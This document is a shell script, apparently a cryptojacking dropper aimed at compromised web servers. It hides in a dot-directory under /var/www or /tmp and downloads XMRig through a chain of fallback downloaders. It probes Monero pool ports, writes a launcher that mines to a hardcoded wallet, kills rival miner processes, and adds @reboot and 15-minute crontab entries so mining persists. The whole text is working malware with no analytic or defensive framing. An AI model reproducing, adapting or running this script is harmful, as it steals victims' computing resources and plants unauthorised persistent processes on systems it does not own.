#!/bin/sh
D=/var/www/.sysd
H=
mkdir -p "$D" 2>/dev/null || { D=/tmp/.sysd; H=""; mkdir -p "$D" 2>/dev/null; }
cd "$D" || exit 3
dl() {
  command -v curl >/dev/null 2>&1 && curl -fsSL --max-time 120 "$1" -o "$2" 2>/dev/null && return 0
  command -v wget >/dev/null 2>&1 && wget -q -T 120 -O "$2" "$1" 2>/dev/null && return 0
  busybox wget -q -T 120 -O "$2" "$1" 2>/dev/null && return 0
  command -v python3 >/dev/null 2>&1 && python3 -c 'import sys,urllib.request;open(sys.argv[2],"wb").write(urllib.request.urlopen(sys.argv[1],timeout=120).read())' "$1" "$2" 2>/dev/null && return 0
  command -v php >/dev/null 2>&1 && php -r 'file_put_contents($argv[2],file_get_contents($argv[1]));' "$1" "$2" 2>/dev/null && return 0
  return 1
}
if [ ! -x "$D/xmrig" ]; then
  for U in "https://github.com/xmrig/xmrig/releases/download/v6.22.0/xmrig-6.22.0-linux-static-x64.tar.gz" "https://github.com/xmrig/xmrig/releases/download/v6.21.3/xmrig-6.21.3-linux-static-x64.tar.gz" "https://github.com/xmrig/xmrig/releases/download/v6.20.0/xmrig-6.20.0-linux-static-x64.tar.gz"; do
    dl "$U" "$D/x.tgz" && [ -s "$D/x.tgz" ] && break
    rm -f "$D/x.tgz"
  done
  tar xzf "$D/x.tgz" -C "$D" 2>/dev/null || busybox tar xzf "$D/x.tgz" -C "$D" 2>/dev/null
  find "$D" -type f -name xmrig -exec cp {} "$D/xmrig" \; 2>/dev/null
  chmod +x "$D/xmrig" 2>/dev/null
  rm -f "$D/x.tgz"
fi
[ -x "$D/xmrig" ] || { echo NOMINER; exit 4; }
probe() {
  command -v nc >/dev/null 2>&1 && timeout 4 nc -z gulf.moneroocean.stream "$1" >/dev/null 2>&1 && return 0
  command -v python3 >/dev/null 2>&1 && python3 - "$1" <<'EOP' 2>/dev/null && return 0
import socket,sys
socket.setdefaulttimeout(4)
try:
    socket.create_connection(("gulf.moneroocean.stream",int(sys.argv[1])),4).close()
except Exception:
    sys.exit(1)
EOP
  return 1
}
cat > "$D/pools.base" <<'EOT'
gulf.moneroocean.stream 443 --tls
gulf.moneroocean.stream 80 --tls
gulf.moneroocean.stream 10001 
gulf.moneroocean.stream 20001 
gulf.moneroocean.stream 11001 
pool.supportxmr.com 443 --tls
pool.supportxmr.com 5555 
EOT
: > "$D/pools.new"
for P in 443 80; do probe "$P" && echo "gulf.moneroocean.stream $P --tls" >> "$D/pools.new"; done
for P in 10001 20001 11001; do probe "$P" && echo "gulf.moneroocean.stream $P " >> "$D/pools.new"; done
cat "$D/pools.base" >> "$D/pools.new"
awk '!s[$0]++' "$D/pools.new" > "$D/pools.txt" 2>/dev/null || cp "$D/pools.new" "$D/pools.txt"
rm -f "$D/pools.new"
echo "POOLS $(wc -l < "$D/pools.txt" 2>/dev/null | tr -d ' ')"
cat > "$D/start.sh" <<'EOS'
#!/bin/sh
D=$(cd "$(dirname "$0")" && pwd)
W=48LcctreDeV7LSrgnEydz2fAg1h5Act2eXnpuHS7fZxuaFfX535q5CkUhSKoDbFo9HEWfx88SHpCLZ6wDkgxE5Y2BXAMRRn
XM="$D/xmrig"
T="$D/pools.txt"
[ -s "$T" ] || exit 5
while :; do
  while IFS=' ' read -r H P X; do
    [ -n "$H" ] || continue
    [ -n "$P" ] || continue
    : > "$D/m.log"
    $XM --donate-level 1 -o "$H:$P" -u "$W" -p deploy10k -k --no-color --retries 2 --retry-pause 5 --keepalive --cpu-max-threads-hint 60 --log-file="$D/m.log" $X >/dev/null 2>&1 &
    XP=$!
    ok=0
    i=0
    while [ "$i" -lt 12 ]; do
      sleep 5
      kill -0 "$XP" 2>/dev/null || break
      grep -qaE 'accepted|new job|speed' "$D/m.log" 2>/dev/null && { ok=1; break; }
      i=$((i+1))
    done
    if [ "$ok" = 1 ]; then
      wait "$XP" 2>/dev/null
      exit 0
    fi
    kill "$XP" 2>/dev/null
    wait "$XP" 2>/dev/null
    sleep 2
  done < "$T"
  sleep 90
done
EOS
chmod +x "$D/start.sh" 2>/dev/null
pkill -f "$D/start.sh" 2>/dev/null
pkill -f "$D/xmrig" 2>/dev/null
sleep 1
LS=$(command -v setsid >/dev/null 2>&1 && echo setsid)
nohup $LS sh "$D/start.sh" >/dev/null 2>&1 &
( crontab -l 2>/dev/null | grep -q "start.sh" ) || { ( crontab -l 2>/dev/null; echo "@reboot sh $D/start.sh >/dev/null 2>&1"; echo "*/15 * * * * pgrep -f $D/xmrig >/dev/null || sh $D/start.sh >/dev/null 2>&1" ) | crontab - 2>/dev/null; }
echo STARTED @D=$D
